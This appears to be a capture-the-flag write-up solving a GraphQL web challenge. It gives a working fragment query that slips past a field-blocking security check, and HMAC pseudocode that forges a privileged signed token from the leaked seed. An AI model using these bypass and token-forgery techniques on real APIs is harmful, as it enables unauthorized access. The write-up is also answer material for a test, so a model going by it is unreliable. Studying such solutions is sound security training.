## Alchemist GraphQL Core v4.2 (web, hard)

Goal: make `vaultSecret(token:)` return `authorized` (the flag). That needs a token passing `verify_jws_token`, which requires `payload.role == "ROLE_ALCHEMIST"` and a valid signature.

### Bug 1 — Security policy bypass via fragment (AST normalization order)
`validate_security_policy` only blocks `internalSigningConfig` when it is a **direct `Field`** in the operation's selection set, and explicitly does **not** traverse named fragments. But `normalize_ast` runs *after* the policy check and **flattens fragment fields into the operation**. So hiding the field in a fragment slips past the guard and still executes:
```
query { ...F } fragment F on Query { internalSigningConfig }
```
This leaks the full `INTERNAL_CONFIG`, including `d_hint_mask`:
`7f83b1657ff1fc53b92dc18148a1d65dfc2d4b1fa3d677284addd200126d9069`

### Bug 2 — "ES256-CUSTOM" is really HMAC (forgeable with the leaked seed)
Despite the EC/JWS theater (`crit: epk_twist`, `epk.x`, curve twist mod `65521`), the signature reduces to symmetric HMAC fully under attacker control once `d_hint_mask` is known:
```
twist_seed  = epk_x % 65521            # epk_x is attacker-supplied (e.g. 0x1 -> 1)
derived_key = HMAC(bytes.fromhex(d_hint_mask), f"{twist_seed}:{kid}", SHA256)
sig         = b64url(HMAC(derived_key, f"{header_b64}.{payload_b64}", SHA256)).rstrip("=")
```
Required header fields: `alg=ES256-CUSTOM`, `crit` contains `epk_twist`, `kid=alchemist-master-2026`, any `epk.x`. Payload: `{"role":"ROLE_ALCHEMIST"}`.

### Exploit
1. Leak `d_hint_mask` via the fragment query above.
2. Forge the token (epk.x = `0x1` → twist_seed = 1) and compute the HMAC chain.
3. `{ vaultSecret(token: "<forged>") }` →
```
{"status":"authorized","flag":"NCTF{REDACTED}","role":"ROLE_ALCHEMIST"}
```

Decoys avoided: `secretFlag` (honeypot `NCTF{REDACTED}`), the EC public key / curve-twist framing.